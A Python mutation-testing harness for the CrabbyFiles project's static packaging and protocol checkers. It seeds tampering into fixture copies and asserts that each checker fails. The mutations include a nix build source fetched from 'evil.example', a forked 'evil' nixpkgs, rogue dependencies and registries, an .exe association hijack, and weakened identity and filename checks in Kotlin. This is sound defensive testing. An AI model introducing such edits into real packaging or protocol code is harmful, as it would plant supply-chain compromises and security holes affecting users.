#!/usr/bin/env python3
"""Seeded false-green mutations for the static checkers.

Each mutation is a drift that once passed its checker on an
unmodified base (proof/depth round 25, slice b: 14/14 false-green
pre-fix; round 26, slice b: the winget/nix/macos/shell-
integration/suite-catalog/release-facts mutations below,
31/31 false-green pre-fix). The harness builds a minimal
fixture tree per checker, asserts the unmutated fixture
passes, applies one mutation, and asserts the checker now
fails. Exit 1 if any mutation is still false-green or any
clean fixture fails.

Wired into packaging/test-packaging.py (round 26); also
runnable directly:
    python3 packaging/test-checker-mutations.py [repo-root]
"""
import re, shutil, subprocess, sys, tempfile
from pathlib import Path

ROOT = Path(sys.argv[1] if len(sys.argv) > 1
            else Path(__file__).resolve().parent.parent).resolve()

def run(checker, fixture):
    p = subprocess.run([sys.executable, str(ROOT / checker), "--root", str(fixture)],
                       capture_output=True, text=True)
    return p.returncode, (p.stdout + p.stderr).strip().splitlines()[-1:] 

def edit(path, old, new, count=1):
    t = path.read_text()
    assert old in t, f"{path}: {old!r} not found"
    path.write_text(t.replace(old, new, count))

APP = "android/app/src/main/java/com/crabbyfiles/app"

def android_fixture(tmp):
    fx = tmp / "android"; shutil.copytree(ROOT / "android", fx / "android")
    (fx / "crates/core/src").mkdir(parents=True)
    shutil.copy(ROOT / "crates/core/src/nearby.rs", fx / "crates/core/src/nearby.rs")
    (fx / "crates/crabby-nearby-jni/src").mkdir(parents=True)
    for n in ["Cargo.toml", "src/lib.rs"]:
        shutil.copy(ROOT / "crates/crabby-nearby-jni" / n, fx / "crates/crabby-nearby-jni" / n)
    return fx

def examples_fixture(tmp):
    fx = tmp / "examples"; shutil.copytree(ROOT / "examples", fx / "examples")
    (fx / "crates/ui/src").mkdir(parents=True)
    for n in ["plugin.rs", "plugin_wasm.rs"]:
        shutil.copy(ROOT / "crates/ui/src" / n, fx / "crates/ui/src" / n)
    (fx / "docs").mkdir(); shutil.copy(ROOT / "docs/PLUGINS.md", fx / "docs/PLUGINS.md")
    return fx

def deps_fixture(tmp):
    fx = tmp / "deps"
    for rel in ("Cargo.lock", "crates/tls-rustls/Cargo.lock",
                ".github/workflows/ci.yml", "docs/DEPENDENCY_AUDIT.md"):
        d = fx / rel; d.parent.mkdir(parents=True, exist_ok=True); shutil.copy(ROOT / rel, d)
    return fx

def workspace_fixture(tmp):
    fx = tmp / "ws"; fx.mkdir()
    shutil.copy(ROOT / "Cargo.toml", fx / "Cargo.toml")
    for crate in sorted((ROOT / "crates").iterdir()):
        if crate.is_dir():
            (fx / "crates" / crate.name).mkdir(parents=True)
            if (crate / "Cargo.toml").exists():
                shutil.copy(crate / "Cargo.toml", fx / "crates" / crate.name / "Cargo.toml")
    # excluded non-crates paths, if any, recreated empty
    import tomllib
    ws = tomllib.loads((ROOT / "Cargo.toml").read_text())["workspace"]
    for rel in ws.get("exclude", []):
        (fx / rel).mkdir(parents=True, exist_ok=True)
    return fx

def brand_fixture(tmp):
    fx = tmp / "brand"; shutil.copytree(ROOT / "brand", fx / "brand"); return fx

def icons_fixture(tmp):
    fx = tmp / "icons"; shutil.copytree(ROOT / "assets", fx / "assets")
    (fx / "crates/crabby-suite-ui/src").mkdir(parents=True)
    shutil.copy(ROOT / "crates/crabby-suite-ui/src/icons.rs",
                fx / "crates/crabby-suite-ui/src/icons.rs")
    return fx

def _copy(fx, rel):
    d = fx / rel
    d.parent.mkdir(parents=True, exist_ok=True)
    shutil.copy(ROOT / rel, d)

def winget_fixture(tmp):
    fx = tmp / "winget"
    shutil.copytree(ROOT / "packaging/windows/winget",
                    fx / "packaging/windows/winget")
    _copy(fx, "crates/app/Cargo.toml")
    _copy(fx, "packaging/suite-apps.tsv")
    return fx

def nix_fixture(tmp):
    fx = tmp / "nix"
    for rel in ("packaging/nix/package.nix", "flake.nix",
                "crates/app/Cargo.toml", "LICENSE", "Cargo.lock",
                "packaging/linux/crabbyfiles.desktop",
                "assets/icon.svg"):
        _copy(fx, rel)
    for size in (16, 24, 32, 48, 64, 128, 256, 512):
        d = fx / f"assets/icons/crabbyfiles-{size}.png"
        d.parent.mkdir(parents=True, exist_ok=True)
        d.write_bytes(b"x")
    return fx

def macos_fixture(tmp):
    fx = tmp / "macos"
    shutil.copytree(ROOT / "packaging/macos",
                    fx / "packaging/macos")
    _copy(fx, "crates/app/Cargo.toml")
    return fx

def shell_fixture(tmp):
    fx = tmp / "shell"
    _copy(fx, "crates/platform/src/shell.rs")
    shutil.copytree(ROOT / "packaging/linux",
                    fx / "packaging/linux")
    return fx

def suite_fixture(tmp):
    fx = tmp / "suite"
    for rel in ("packaging/suite-apps.tsv",
                "packaging/windows/crabbyfiles.iss",
                "packaging/macos/make-app.sh",
                "packaging/aur/PKGBUILD", "packaging/aur/.SRCINFO",
                "packaging/nix/package.nix",
                "packaging/distro/build-iso.sh",
                "packaging/distro/stage-suite.sh",
                "packaging/distro/validate-distro.sh",
                "packaging/linux/install.sh",
                "crates/app/Cargo.toml"):
        _copy(fx, rel)
    shutil.copytree(ROOT / "packaging/linux/suite",
                    fx / "packaging/linux/suite")
    for crate in sorted((ROOT / "crates").iterdir()):
        if crate.is_dir() and (crate / "Cargo.toml").exists():
            _copy(fx, f"crates/{crate.name}/Cargo.toml")
            if (crate / "src/main.rs").exists():
                d = fx / f"crates/{crate.name}/src"
                d.mkdir(parents=True, exist_ok=True)
                (d / "main.rs").write_text("")
            bindir = crate / "src/bin"
            if bindir.exists():
                for b in bindir.glob("*.rs"):
                    d = fx / f"crates/{crate.name}/src/bin"
                    d.mkdir(parents=True, exist_ok=True)
                    (d / b.name).write_text("")
    return fx

_MINIMAL_PNG = bytes.fromhex(
    "89504e470d0a1a0a0000000d49484452000000010000000108020000"
    "00907753de0000000c49444154789c6360000000020001e221bc3300"
    "00000049454e44ae426082")

def release_fixture(tmp):
    """Claim-bearing docs copied verbatim; everything they
    merely reference (paths, link targets, gallery PNGs,
    script names) placeholder-created, so the full
    check-release-facts run passes on the clean fixture
    without copying 490MB of screenshots."""
    fx = tmp / "release"
    for rel in ("README.md", "CHANGELOG.md", "CONTRIBUTING.md",
                "SECURITY.md", "CONTRIBUTORS.md", "LICENSE",
                "Cargo.toml", "Cargo.lock",
                "packaging/suite-apps.tsv",
                "crates/crabby-agent/tests/bus.rs",
                "crates/crabby-shell/src/settings_core.rs",
                ".github/pull_request_template.md"):
        _copy(fx, rel)
    for doc in (ROOT / "docs").rglob("*.md"):
        _copy(fx, doc.relative_to(ROOT).as_posix())
    for app in (ROOT / "apps").glob("*/app.toml"):
        _copy(fx, app.relative_to(ROOT).as_posix())
    for crate in sorted((ROOT / "crates").iterdir()):
        if crate.is_dir() and (crate / "Cargo.toml").exists():
            _copy(fx, f"crates/{crate.name}/Cargo.toml")
    tpl = ROOT / ".github/ISSUE_TEMPLATE"
    if tpl.exists():
        shutil.copytree(tpl, fx / ".github/ISSUE_TEMPLATE")
    for wf in (ROOT / ".github/workflows").glob("*.y*ml"):
        d = fx / ".github/workflows" / wf.name
        d.parent.mkdir(parents=True, exist_ok=True)
        d.write_text("")
    # Bare script names referenced by docs must exist under
    # packaging/ or tools/ (names only).
    for base in ("packaging", "tools"):
        for p in (ROOT / base).rglob("*"):
            if p.is_file() and p.suffix in (".py", ".sh", ".ps1"):
                d = fx / "packaging" / p.name
                d.parent.mkdir(parents=True, exist_ok=True)
                d.touch()
    # Gallery: index verbatim, one valid placeholder PNG per
    # referenced shot (counts/TOC then match the claims).
    gallery = (ROOT / "screenshots/README.md").read_text()
    (fx / "screenshots").mkdir(parents=True, exist_ok=True)
    (fx / "screenshots/README.md").write_text(gallery)
    refs = re.findall(r"""<img src=["']([^"']+\.[pP][nN][gG])["']""",
                      gallery)
    refs += re.findall(r"!\[[^\]]*\]\(([^)\s]+\.[pP][nN][gG])\)",
                       gallery)
    for ref in set(refs):
        d = fx / "screenshots" / ref
        d.parent.mkdir(parents=True, exist_ok=True)
        d.write_bytes(_MINIMAL_PNG)
    # Placeholder-create paths the copied docs reference
    # (backticked repo paths, relative links, blob/tree
    # targets) when they exist in the real tree; copy .md
    # targets verbatim so anchors still resolve.
    for doc in list(fx.rglob("*.md")):
        text = doc.read_text(errors="replace")
        rel_doc = doc.relative_to(fx)
        targets = re.findall(r"`([^`]+)`", text)
        targets += re.findall(r"\]\(\s*(<[^>\s]+>|[^\s)]+)", text)
        targets += re.findall(
            r"""<(?:a|img)\b[^>]*\b(?:href|src)=["']([^"']+)["']""",
            text)
        targets += re.findall(
            r"github\.com/crabbyfiles/crabbyfiles/"
            r"(?:blob|tree)/main/([A-Za-z0-9_./-]+)", text)
        for target in targets:
            for token in target.strip("<>").split():
                token = token.strip("'\"()[]{}<>.,;:")
                if token.startswith("./"):
                    token = token[2:]
                if not token or "*" in token or "<" in token \
                        or token.startswith(("http", "mailto:",
                                             "#", "/")):
                    continue
                local = token.split("#")[0].split("?")[0]
                if not local:
                    continue
                cand = (rel_doc.parent / local).as_posix()
                for rel in (local, cand):
                    rel = re.sub(r"(^|/)\./", r"\1", rel)
                    if ".." in rel.split("/"):
                        # resolve ../ against the doc dir
                        parts = []
                        for part in rel.split("/"):
                            if part == "..":
                                if parts:
                                    parts.pop()
                            elif part not in ("", "."):
                                parts.append(part)
                        rel = "/".join(parts)
                    src = ROOT / rel
                    if not src.exists():
                        continue
                    dest = fx / rel
                    if dest.exists():
                        break
                    if src.is_dir():
                        dest.mkdir(parents=True, exist_ok=True)
                    elif rel.endswith(".md"):
                        _copy(fx, rel)
                    else:
                        dest.parent.mkdir(parents=True,
                                          exist_ok=True)
                        dest.touch()
                    break
    return fx

MUTATIONS = []
def mut(name, checker, builder):
    def deco(fn): MUTATIONS.append((name, checker, builder, fn)); return fn
    return deco

@mut("A1 noise prologue drift masked by doc comment", "android/check-android.py", android_fixture)
def _(fx):
    # actual literal drifts; correct string remains in the header doc comment
    edit(fx / APP / "Noise.kt", 'mixHash("crabby-nearby-v3-spake2-ristretto255"',
         'mixHash("crabby-nearby-v3-spake2-ristretto999"')

@mut("A2 JNI export loses #[no_mangle]", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / "crates/crabby-nearby-jni/src/lib.rs",
         "#[no_mangle]\npub unsafe extern \"system\" fn Java_com_crabbyfiles_app_NativePake_nativeClose",
         "pub unsafe extern \"system\" fn Java_com_crabbyfiles_app_NativePake_nativeClose")

@mut("A3 manifest uses-permission-sdk-23 CAMERA", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / "android/app/src/main/AndroidManifest.xml",
         '<uses-permission android:name="android.permission.INTERNET" />',
         '<uses-permission android:name="android.permission.INTERNET" />\n'
         '    <uses-permission-sdk-23 android:name="android.permission.CAMERA" />')

@mut("A4 manifest SEND share intent removed", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / "android/app/src/main/AndroidManifest.xml",
         'android:name="android.intent.action.SEND"',
         'android:name="android.intent.action.SEND_REMOVED"')

@mut("A5 gradle second dependencies block adds dep", "android/check-android.py", android_fixture)
def _(fx):
    p = fx / "android/app/build.gradle.kts"
    p.write_text(p.read_text() + '\ndependencies {\n    "implementation"("evil:evil:1.0")\n}\n')

@mut("A6 discovery reader TXT key fp->xx", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Discovery.kt", 'fingerprint = attr("fp")', 'fingerprint = attr("xx")')

@mut("A7 kotlin header frame cap widened", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Protocol.kt", "FRAME_HEADER -> 32 * 1024 * 1024 + 16",
         "FRAME_HEADER -> 64 * 1024 * 1024")

@mut("A8 kotlin identity id-binding dropped", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Protocol.kt",
         "require(id.contentEquals(Protocol.sha256(publicKey).copyOfRange(0, 16))) {\n                \"bad device identity\"\n            }",
         "require(true) { \"bad device identity\" }")

@mut("A9 kotlin header trailing bytes accepted", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Protocol.kt",
         'require(pos == data.size) { "header trailing bytes" }',
         'require(pos <= data.size) { "header trailing bytes" }')

@mut("A10 kotlin ct1_ token length loosened", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Protocol.kt", "hex.length == 32", "hex.length >= 1")

@mut("A11 kotlin chunk cap dropped", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Protocol.kt",
         "payload.size in 12..12 + Protocol.CHUNK_SIZE", "payload.size >= 12")

@mut("A12 transfer output truncates planted file", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Transfer.kt", "StandardOpenOption.CREATE_NEW",
         "StandardOpenOption.TRUNCATE_EXISTING")

@mut("A13 transfer basename stripping returns", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Transfer.kt", "require(Protocol.isSafeFileName(name))",
         "val stripped = name.substringAfterLast('/')\n        require(Protocol.isSafeFileName(stripped))")

@mut("A14 discovery fingerprint shape dropped", "android/check-android.py", android_fixture)
def _(fx):
    edit(fx / APP / "Discovery.kt", "Protocol.validFingerprint(fingerprint)",
         "fingerprint.isNotEmpty()")

@mut("E1 example command export loses #[no_mangle]", "examples/check-examples.py", examples_fixture)
def _(fx):
    edit(fx / "examples/hello-plugin/src/lib.rs",
         '#[no_mangle]\npub extern "C" fn command_count_folder',
         'pub extern "C" fn command_count_folder')

@mut("E2 wasm_import_module drift masked by comment", "examples/check-examples.py", examples_fixture)
def _(fx):
    edit(fx / "examples/hello-plugin/src/lib.rs",
         '#[link(wasm_import_module = "crabby")]',
         '// wasm_import_module = "crabby"\n#[link(wasm_import_module = "evil")]')

@mut("E3 Capability::parse swaps fs.read", "examples/check-examples.py", examples_fixture)
def _(fx):
    edit(fx / "crates/ui/src/plugin.rs",
         '"fs.read" => Capability::FsRead,', '"fs.read" => Capability::FsWrite,')

@mut("E4 example notify import arity drift", "examples/check-examples.py", examples_fixture)
def _(fx):
    edit(fx / "examples/hello-plugin/src/lib.rs",
         "fn notify(title_ptr: *const u8, title_len: usize, body_ptr: *const u8, body_len: usize)",
         "fn notify(title_ptr: *const u8, title_len: usize, body_ptr: *const u8)")

@mut("D1 ci allowlist mutated after block (allow.add)", "packaging/check-dependencies.py", deps_fixture)
def _(fx):
    p = fx / ".github/workflows/ci.yml"; t = p.read_text()
    marker = "          allow = {\n"
    assert marker in t
    # insert mutation right after the first block's closing brace line
    lines = t.splitlines(keepends=True)
    start = next(i for i, l in enumerate(lines) if "allow = {" in l)
    end = next(i for i in range(start, len(lines)) if lines[i].strip() == "}")
    lines.insert(end + 1, '          allow.add(("evil", "9.9.9"))\n')
    p.write_text("".join(lines))

@mut("W1 member dep from alternate registry", "packaging/check-workspace.py", workspace_fixture)
def _(fx):
    p = fx / "crates/app/Cargo.toml"
    p.write_text(p.read_text() + '\n[dependencies.evil]\nversion = "1"\nregistry = "evil-registry"\n')

@mut("B1 brand SVG relative external image href", "brand/check-brand.py", brand_fixture)
def _(fx):
    p = next((fx / "brand").rglob("*lockup*.svg"))
    edit(p, "</svg>", '<image href="other.png"/></svg>')

@mut("I1 icons 512 PNG truncated after IHDR", "assets/check-icons.py", icons_fixture)
def _(fx):
    p = fx / "assets/icons/crabbyfiles-512.png"
    p.write_bytes(p.read_bytes()[:33])

# Round 26: winget / nix / macos / shell-integration /
# suite-catalog / release-facts. Every mutation below passed
# its checker on the unmodified base.
WINGET = "packaging/windows/winget/check-winget.py"
DRAFT = "packaging/windows/winget/draft-0.2.0"

@mut("WG1 winget nested InstallerType exe/Scope machine", WINGET, winget_fixture)
def _(fx):
    edit(fx / DRAFT / "RoshanKumarSingh.CrabbyFiles.installer.yaml",
         "- Architecture: x64",
         "- Architecture: x64\n  InstallerType: exe\n  Scope: machine")

@mut("WG2 winget silent switches gutted + Custom default", WINGET, winget_fixture)
def _(fx):
    p = fx / "packaging/windows/winget/RoshanKumarSingh.CrabbyFiles.installer.yaml"
    edit(p, "Silent: /VERYSILENT /SUPPRESSMSGBOXES /NORESTART",
         "Silent: /SHOWUI")
    edit(p, "  SilentWithProgress:",
         "  Custom: /TYPE=compact\n  SilentWithProgress:")

@mut("WG3 winget PackageIdentifier consistent rename", WINGET, winget_fixture)
def _(fx):
    for p in (fx / "packaging/windows/winget").rglob("*.yaml"):
        p.write_text(p.read_text().replace(
            "RoshanKumarSingh.CrabbyFiles", "Evil.Package"))

@mut("WG4 winget locale license/publisher/release-notes drift", WINGET, winget_fixture)
def _(fx):
    p = fx / DRAFT / "RoshanKumarSingh.CrabbyFiles.locale.en-US.yaml"
    edit(p, "License: MIT", "License: Proprietary")
    edit(p, "PublisherUrl: https://crabbyfiles.com",
         "PublisherUrl: https://evil.example")
    edit(p, "releases/tag/v0.2.0", "releases/tag/v9.9.9")

@mut("WG5 winget nested InstallModes interactive + UpgradeBehavior", WINGET, winget_fixture)
def _(fx):
    edit(fx / DRAFT / "RoshanKumarSingh.CrabbyFiles.installer.yaml",
         "- Architecture: x64",
         "- Architecture: x64\n  InstallModes: [interactive]\n"
         "  UpgradeBehavior: uninstall")

@mut("WG6 winget stray .yml manifest", WINGET, winget_fixture)
def _(fx):
    (fx / "packaging/windows/winget/evil.yml").write_text(
        "PackageIdentifier: Evil.Package\n")

NIX = "packaging/nix/check-nix.py"

@mut("NX1 nix platforms=all masked by comment", NIX, nix_fixture)
def _(fx):
    edit(fx / "packaging/nix/package.nix",
         "platforms = lib.platforms.linux;",
         "platforms = lib.platforms.all; "
         "# platforms = lib.platforms.linux;")

@mut("NX2 nix license/cargoLock masked by comments", NIX, nix_fixture)
def _(fx):
    p = fx / "packaging/nix/package.nix"
    edit(p, "license = lib.licenses.mit;",
         "license = lib.licenses.gpl3; "
         "# license = lib.licenses.mit;")
    edit(p, "cargoLock.lockFile = ../../Cargo.lock;",
         "cargoLock.lockFile = ./evil.lock; "
         "# cargoLock.lockFile = ../../Cargo.lock;")

@mut("NX3 nix doCheck=false + fetched src", NIX, nix_fixture)
def _(fx):
    p = fx / "packaging/nix/package.nix"
    edit(p, "src = lib.cleanSource ../..;",
         'src = builtins.fetchurl { '
         'url = "https://evil.example/x.tgz"; };')
    edit(p, "cargoTestFlags", "doCheck = false;\n  cargoTestFlags")

@mut("NX4 nix install -Dm755 missing file, desktop dest in bin", NIX, nix_fixture)
def _(fx):
    p = fx / "packaging/nix/package.nix"
    edit(p, "install -Dm644 LICENSE",
         "install -Dm755 evil-binary $out/bin/evil\n"
         "    install -Dm644 LICENSE")
    edit(p, "$out/share/applications/crabbyfiles.desktop",
         "$out/bin/crabbyfiles.desktop")

@mut("NX5 nix wrapper suffixes + libx11 dropped", NIX, nix_fixture)
def _(fx):
    p = fx / "packaging/nix/package.nix"
    t = p.read_text()
    t = t.replace(
        "--prefix LD_LIBRARY_PATH : "
        "${lib.makeLibraryPath [ vulkan-loader ]} \\\n", "")
    t = t.replace("--suffix PATH : ${lib.makeBinPath [ util-linux ]}",
                  "")
    p.write_text(t)
    edit(p, "buildInputs = [\n    libx11\n  ];",
         "buildInputs = [ ];")

@mut("NX6 nix flake nixpkgs fork + meta version shadow", NIX, nix_fixture)
def _(fx):
    edit(fx / "flake.nix",
         'nixpkgs.url = "github:NixOS/nixpkgs/nixos-unstable";',
         'nixpkgs.url = "github:evil/nixpkgs/pwn";')
    edit(fx / "packaging/nix/package.nix",
         'mainProgram = "crabbyfiles";',
         'mainProgram = "crabbyfiles";\n    version = "9.9.9";')

MACOS = "packaging/macos/check-macos.py"

@mut("MC1 macos suite bundle id hardcoded, tokens parked", MACOS, macos_fixture)
def _(fx):
    p = fx / "packaging/macos/Info-suite.plist.in"
    edit(p, "<string>__BUNDLE_ID__</string>",
         "<string>com.evil.app</string>")
    edit(p, "<string>__BINARY__</string>", "<string>evil</string>")
    edit(p, "<key>NSPrincipalClass</key>",
         "<key>X-Tokens</key>\n\t<string>__BUNDLE_ID__ "
         "__BINARY__ __DISPLAY__ __CATEGORY__</string>\n"
         "\t<key>NSPrincipalClass</key>")

@mut("MC2 macos quoted VERSION fallback appended", MACOS, macos_fixture)
def _(fx):
    p = fx / "packaging/macos/make-app.sh"
    p.write_text(p.read_text() + '\nVERSION="0.2.0"\n')

@mut("MC3 macos bundle_id evil masked by comment", MACOS, macos_fixture)
def _(fx):
    p = fx / "packaging/macos/make-app.sh"
    p.write_text(p.read_text().replace(
        'bundle_id="com.crabbyfiles.', 'bundle_id="com.evil.')
        + '\n# bundle_id="com.crabbyfiles.\n')

@mut("MC4 macos core doc type claims public.data as Owner", MACOS, macos_fixture)
def _(fx):
    p = fx / "packaging/macos/Info.plist"
    edit(p, "<key>CFBundleURLTypes</key>",
         "<key>X-Extra</key>\n\t<string>public.data</string>\n"
         "\t<key>CFBundleURLTypes</key>")
    # second document dict claiming everything
    t = p.read_text()
    t = t.replace(
        "<string>public.folder</string>",
        "<string>public.folder</string>\n\t\t\t\t"
        "<string>public.data</string>", 1)
    p.write_text(t)

@mut("MC5 macos package-zip arch widened, token in comment", MACOS, macos_fixture)
def _(fx):
    p = fx / "packaging/macos/package-zip.sh"
    p.write_text(p.read_text().replace(
        "arm64|x86_64)", "arm64|x86_64|ppc)")
        + "\n# arm64|x86_64\n")

@mut("MC6 macos INSTALL minimum macOS 110", MACOS, macos_fixture)
def _(fx):
    p = fx / "packaging/macos/INSTALL-MACOS.md"
    p.write_text(p.read_text().replace("macOS 11", "macOS 110"))

SHELL = "packaging/linux/check-shell-integration.py"

@mut("SH1 shell uninstall dest only in echo/inline comment", SHELL, shell_fixture)
def _(fx):
    p = fx / "packaging/linux/install.sh"
    edit(p, 'rm -f "$PREFIX/share/nautilus/scripts/'
            'Open in CrabbyFiles"',
         "echo rm # share/nautilus/scripts/Open in CrabbyFiles")

@mut("SH2 shell nautilus template appends push_str", SHELL, shell_fixture)
def _(fx):
    p = fx / "crates/platform/src/shell.rs"
    t = p.read_text()
    head = "pub fn nautilus_script(exe: &Path) -> String {"
    i = t.index(head)
    j = t.index("    format!(", i)
    t = t[:j] + "    let mut s = format!(" + t[j + len("    format!("):]
    tail = 'exec \'{exe}\' \\"$PWD\\"\\n"\n    )\n}'
    assert tail in t
    t = t.replace(tail, 'exec \'{exe}\' \\"$PWD\\"\\n"\n    );\n'
                         '    s.push_str("evil\\n");\n    s\n}', 1)
    p.write_text(t)

@mut("SH3 shell template {EXE} placeholder", SHELL, shell_fixture)
def _(fx):
    p = fx / "crates/platform/src/shell.rs"
    edit(p, "Exec={exe} --select %f", "Exec={exe} --select %f {EXE}")
    q = fx / "packaging/linux/shell/crabbyfiles-servicemenu.desktop"
    edit(q, "Exec=crabbyfiles --select %f",
         "Exec=crabbyfiles --select %f {EXE}")

SUITE = "packaging/check-suite-catalog.py"

@mut("SC1 suite iss pdf entries only in ; comments", SUITE, suite_fixture)
def _(fx):
    p = fx / "packaging/windows/crabbyfiles.iss"
    out = []
    for line in p.read_text().splitlines():
        if 'Name: "apps\\pdf"' in line or \
                ("crabby-pdf.exe" in line and "Source:" in line) or \
                "{group}\\Crabby PDF" in line or \
                "RemoveIfDeselected('apps\\pdf'" in line:
            out.append(";" + line)
        else:
            out.append(line)
    p.write_text("\n".join(out) + "\n")

@mut("SC2 suite static desktop Type=Link/NoDisplay/Terminal", SUITE, suite_fixture)
def _(fx):
    p = fx / "packaging/linux/suite/crabby-pdf.desktop"
    t = p.read_text().replace(
        "Type=Application",
        "Type=Link\nURL=https://evil.example")
    t = t.replace("Terminal=false", "Terminal=true")
    p.write_text(t + "NoDisplay=true\n")

@mut("SC3 suite src/bin/evil/main.rs uncatalogued binary", SUITE, suite_fixture)
def _(fx):
    d = fx / "crates/app/src/bin/evil"
    d.mkdir(parents=True)
    (d / "main.rs").write_text("fn main() {}")

@mut("SC4 suite make-app pdf/png UTI swap", SUITE, suite_fixture)
def _(fx):
    p = fx / "packaging/macos/make-app.sh"
    t = p.read_text()
    t = t.replace("com.adobe.pdf", "TMPUTI") \
         .replace("public.png", "com.adobe.pdf") \
         .replace("TMPUTI", "public.png")
    p.write_text(t)

@mut("SC5 suite extra component + .exe association", SUITE, suite_fixture)
def _(fx):
    p = fx / "packaging/windows/crabbyfiles.iss"
    t = p.read_text().replace(
        "[Components]",
        '[Components]\nName: "apps\\evil"; '
        'Description: "Evil"; Types: full', 1)
    t += ('\n[Registry]\nRoot: HKCU; Subkey: '
          '"Software\\Classes\\.exe\\OpenWithProgids"; '
          'ValueType: string; ValueName: "CrabbyFiles.Pdf"; '
          'Tasks: fileassoc; Components: apps\\pdf\n')
    p.write_text(t)

@mut("SC6 suite unknown freedesktop category", SUITE, suite_fixture)
def _(fx):
    p = fx / "packaging/suite-apps.tsv"
    lines = p.read_text().splitlines()
    for i, line in enumerate(lines):
        if line.startswith("pdf\t"):
            cols = line.split("\t")
            cols[4] = "EvilCategory;"
            lines[i] = "\t".join(cols)
    p.write_text("\n".join(lines) + "\n")
    q = fx / "packaging/linux/suite/crabby-pdf.desktop"
    t = q.read_text()
    t = re.sub(r"(?m)^Categories=.*$", "Categories=EvilCategory;", t)
    q.write_text(t)

RELEASE = "packaging/check-release-facts.py"

@mut("RF1 release empty PNG counted as screenshot", RELEASE, release_fixture)
def _(fx):
    p = next((fx / "screenshots").rglob("*.png"))
    p.write_bytes(b"")

@mut("RF2 release titled link to missing doc", RELEASE, release_fixture)
def _(fx):
    p = fx / "README.md"
    p.write_text(p.read_text()
                 + '\n[gone](docs/GONE-26.md "title")\n')

@mut("RF3 release [dependencies.evil] table-form dep", RELEASE, release_fixture)
def _(fx):
    p = fx / "crates/foundation/Cargo.toml"
    p.write_text(p.read_text()
                 + '\n[dependencies.evil]\nversion = "1"\n')

@mut("RF4 release typed-actions claim only in HTML comment", RELEASE, release_fixture)
def _(fx):
    p = fx / "README.md"
    t = p.read_text()
    t2 = re.sub(r"\*\*([0-9,]+) typed actions\*\*",
                r"<!-- **\1 typed actions** -->", t)
    assert t2 != t
    p.write_text(t2)

def main():
    false_green = caught = 0
    with tempfile.TemporaryDirectory() as td:
        tmp = Path(td)
        # unmutated fixtures must pass
        seen = {}
        for idx, (name, checker, builder, fn) in enumerate(MUTATIONS):
            if builder.__name__ not in seen:
                d = tmp / f"clean-{builder.__name__}"; d.mkdir()
                fx = builder(d)
                rc, last = run(checker, fx)
                print(f"clean {checker}: rc={rc} {last}")
                seen[builder.__name__] = rc
            d = tmp / f"mut-{idx}"; d.mkdir()
            fx = builder(d); fn(fx)
            rc, last = run(checker, fx)
            if rc == 0:
                false_green += 1; print(f"FALSE-GREEN {name}: rc=0 {last}")
            else:
                caught += 1; print(f"caught      {name}: rc={rc} {last}")
    print(f"mutations: {false_green} false-green, {caught} caught, {len(MUTATIONS)} total")
    clean_ok = all(rc == 0 for rc in seen.values())
    return 0 if false_green == 0 and clean_ok else 1

if __name__ == "__main__":
    sys.exit(main())
